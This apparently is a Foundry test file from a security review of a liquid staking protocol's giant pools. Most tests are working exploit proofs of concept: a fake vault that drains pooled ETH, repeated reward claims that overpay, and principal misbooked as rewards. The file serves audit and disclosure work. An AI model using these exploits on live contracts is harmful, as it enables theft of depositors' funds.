pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import "forge-std/console.sol";
import { TestUtils, MockLiquidStakingManager, MockAccountManager } from "../utils/TestUtils.sol";
import { GiantMevAndFeesPool } from "../../contracts/liquid-staking/GiantMevAndFeesPool.sol";
import { GiantSavETHVaultPool } from "../../contracts/liquid-staking/GiantSavETHVaultPool.sol";
import { StakingFundsVault } from "../../contracts/liquid-staking/StakingFundsVault.sol";
import { LPToken } from "../../contracts/liquid-staking/LPToken.sol";
import { MockSavETHVault } from "../../contracts/testing/liquid-staking/MockSavETHVault.sol";
import { MockGiantSavETHVaultPool } from "../../contracts/testing/liquid-staking/MockGiantSavETHVaultPool.sol";

/// Fake vault: reports a genuine liquid staking manager, keeps any ETH sent to it
contract FakeVault {
    address public mgr;
    address public owner;
    constructor(address _mgr) { mgr = _mgr; owner = msg.sender; }
    function liquidStakingNetworkManager() external view returns (address) { return mgr; }
    function liquidStakingManager() external view returns (address) { return mgr; }
    function batchDepositETHForStaking(bytes[] calldata, uint256[] calldata) external payable {}
    function claimRewards(address, bytes[] calldata) external {}
    function sweep() external { payable(owner).transfer(address(this).balance); }
    receive() external payable {}
}

contract ReviewATest is TestUtils {
    MockGiantSavETHVaultPool giantSavETHPool;
    GiantMevAndFeesPool giantFeesAndMevPool;

    address attacker = address(0xBAD);
    address victim = address(0xBEEF);

    function setUp() public {
        vm.startPrank(accountFive);
        factory = createMockLSDNFactory();
        vm.stopPrank();
        manager = deployNewLiquidStakingNetwork(factory, admin, true, "LSDN");
        savETHVault = MockSavETHVault(address(manager.savETHVault()));
        stakingFundsVault = getStakingFundsVaultFromManager(manager);
        giantSavETHPool = new MockGiantSavETHVaultPool(factory, savETHVault.dETHToken());
        giantFeesAndMevPool = new GiantMevAndFeesPool(factory);
    }

    function _one(bytes memory k) internal pure returns (bytes[][] memory a) {
        a = new bytes[][](1);
        a[0] = new bytes[](1);
        a[0][0] = k;
    }

    function _oneU(uint256 v) internal pure returns (uint256[][] memory a) {
        a = new uint256[][](1);
        a[0] = new uint256[](1);
        a[0][0] = v;
    }

    /// A-01: anyone drains idle ETH of both giant pools through a fake vault that reports a real manager
    function testA01_fakeVaultDrainsGiantPools() public {
        vm.deal(victim, 20 ether);
        vm.startPrank(victim);
        giantFeesAndMevPool.depositETH{value: 10 ether}(10 ether);
        giantSavETHPool.depositETH{value: 10 ether}(10 ether);
        vm.stopPrank();

        vm.startPrank(attacker);
        FakeVault fake = new FakeVault(address(manager));
        giantFeesAndMevPool.batchDepositETHForStaking(
            getAddressArrayFromValues(address(fake)), getUint256ArrayFromValues(10 ether), _one(blsPubKeyOne), _oneU(10 ether)
        );
        giantSavETHPool.batchDepositETHForStaking(
            getAddressArrayFromValues(address(fake)), getUint256ArrayFromValues(10 ether), _one(blsPubKeyOne), _oneU(10 ether)
        );
        fake.sweep();
        vm.stopPrank();

        assertEq(attacker.balance, 20 ether, "attacker took all idle ETH");
        assertEq(address(giantFeesAndMevPool).balance, 0);
        assertEq(address(giantSavETHPool).balance, 0);
        // victim still holds giant LP that nothing backs
        assertEq(giantFeesAndMevPool.lpTokenETH().balanceOf(victim), 10 ether);
        assertEq(giantSavETHPool.lpTokenETH().balanceOf(victim), 10 ether);
    }

    /// A-04: every burn of gMevETH calls beforeTokenTransfer(_, address(0)) which reverts "Zero address"
    function testA04_giantMevWithdrawAlwaysReverts() public {
        vm.deal(victim, 1 ether);
        vm.prank(victim);
        giantFeesAndMevPool.depositETH{value: 1 ether}(1 ether);
        assertEq(giantFeesAndMevPool.idleETH(), 1 ether);

        vm.warp(block.timestamp + 2 days);
        vm.prank(victim);
        vm.expectRevert(bytes("Zero address"));
        giantFeesAndMevPool.withdrawETH(1 ether);

        assertEq(address(giantFeesAndMevPool).balance, 1 ether);
        assertEq(victim.balance, 0);
    }

    /// A-05: GiantSavETHVaultPool has no receive/fallback, so ETH from a savETH vault can never come back
    function testA05_giantSavETHCannotBringUnusedETHBack() public {
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        vm.deal(victim, 24 ether);
        vm.prank(victim);
        giantSavETHPool.depositETH{value: 24 ether}(24 ether);
        giantSavETHPool.batchDepositETHForStaking(
            getAddressArrayFromValues(address(savETHVault)), getUint256ArrayFromValues(24 ether), _one(blsPubKeyOne), _oneU(24 ether)
        );
        vm.warp(block.timestamp + 1 hours);

        LPToken[][] memory lps = new LPToken[][](1);
        lps[0] = new LPToken[](1);
        lps[0][0] = savETHVault.lpTokenForKnot(blsPubKeyOne);
        vm.expectRevert(bytes("Transfer failed"));
        giantSavETHPool.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(address(savETHVault)), lps, _oneU(24 ether));
    }

    /// A-05b: GiantMevAndFeesPool takes back unused ETH without restoring idleETH: principal is booked as rewards,
    /// a late depositor collects part of it, and the ETH can never be redeployed
    function testA05b_giantMevBringBackBooksPrincipalAsRewards() public {
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        vm.deal(victim, 4 ether);
        vm.prank(victim);
        giantFeesAndMevPool.depositETH{value: 4 ether}(4 ether);
        giantFeesAndMevPool.batchDepositETHForStaking(
            getAddressArrayFromValues(address(stakingFundsVault)), getUint256ArrayFromValues(4 ether), _one(blsPubKeyOne), _oneU(4 ether)
        );
        assertEq(giantFeesAndMevPool.idleETH(), 0);
        vm.warp(block.timestamp + 1 hours);

        LPToken[][] memory lps = new LPToken[][](1);
        lps[0] = new LPToken[](1);
        lps[0][0] = stakingFundsVault.lpTokenForKnot(blsPubKeyOne);
        vm.prank(attacker); // permissionless
        giantFeesAndMevPool.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(address(stakingFundsVault)), lps, _oneU(4 ether));
        assertEq(address(giantFeesAndMevPool).balance, 4 ether);
        assertEq(giantFeesAndMevPool.idleETH(), 0, "idleETH not restored");
        assertEq(giantFeesAndMevPool.totalRewardsReceived(), 4 ether, "principal counted as rewards");

        // ETH cannot be redeployed: idleETH -= 4 ether underflows
        vm.expectRevert();
        giantFeesAndMevPool.batchDepositETHForStaking(
            getAddressArrayFromValues(address(stakingFundsVault)), getUint256ArrayFromValues(4 ether), _one(blsPubKeyOne), _oneU(4 ether)
        );

        // the returned principal is paid out as a "reward" while the holder keeps the giant LP
        FakeVault noop = new FakeVault(address(manager));
        bytes[][] memory keys = new bytes[][](1);
        keys[0] = new bytes[](0);
        vm.prank(victim);
        giantFeesAndMevPool.claimRewards(victim, getAddressArrayFromValues(address(noop)), keys);
        assertEq(victim.balance, 4 ether, "principal paid out as reward");
        assertEq(giantFeesAndMevPool.lpTokenETH().balanceOf(victim), 4 ether, "LP still outstanding, now unbacked");

        // a new LP (attacker label reused as an honest second depositor) deposits; the only capital in the pool is theirs,
        // yet later rewards are split with the unbacked LP
        address bob = address(0xB0B);
        vm.deal(bob, 4 ether);
        vm.prank(bob);
        giantFeesAndMevPool.depositETH{value: 4 ether}(4 ether);
        (bool ok,) = address(giantFeesAndMevPool).call{value: 2 ether}(""); assertTrue(ok);
        vm.prank(victim);
        giantFeesAndMevPool.claimRewards(victim, getAddressArrayFromValues(address(noop)), keys);
        assertEq(victim.balance, 5 ether, "unbacked LP takes half of rewards earned on bob's capital");
    }

    /// A-02 (giant pool): claimed[user] = due instead of the cumulative entitlement lets a holder claim again and again
    function testA02_giantMevRepeatedClaimDrains() public {
        vm.deal(victim, 5 ether);
        vm.deal(attacker, 1 ether);
        vm.prank(victim);
        giantFeesAndMevPool.depositETH{value: 1 ether}(1 ether);
        vm.prank(attacker);
        giantFeesAndMevPool.depositETH{value: 1 ether}(1 ether);

        FakeVault noop = new FakeVault(address(manager));
        address[] memory vaults = getAddressArrayFromValues(address(noop));
        bytes[][] memory keys = new bytes[][](1);
        keys[0] = new bytes[](0);

        // 2 ETH of rewards in two rounds; attacker is fairly owed 1 ETH in total
        (bool ok,) = address(giantFeesAndMevPool).call{value: 1 ether}(""); assertTrue(ok);
        vm.prank(attacker); giantFeesAndMevPool.claimRewards(attacker, vaults, keys);
        (ok,) = address(giantFeesAndMevPool).call{value: 1 ether}(""); assertTrue(ok);
        vm.prank(attacker); giantFeesAndMevPool.claimRewards(attacker, vaults, keys);
        assertEq(attacker.balance, 1 ether, "fair share so far");

        // no new rewards: claiming again still pays
        for (uint256 i; i < 4; ++i) {
            vm.prank(attacker); giantFeesAndMevPool.claimRewards(attacker, vaults, keys);
        }
        console.log("attacker got", attacker.balance);
        console.log("pool left", address(giantFeesAndMevPool).balance, "idleETH", giantFeesAndMevPool.idleETH());
        assertGt(attacker.balance, 1 ether, "attacker took more than owed");
        // pool can no longer cover the victim's idle deposit plus the victim's 1 ETH of rewards
        assertLt(address(giantFeesAndMevPool).balance, 2 ether + 1 ether);
    }
}
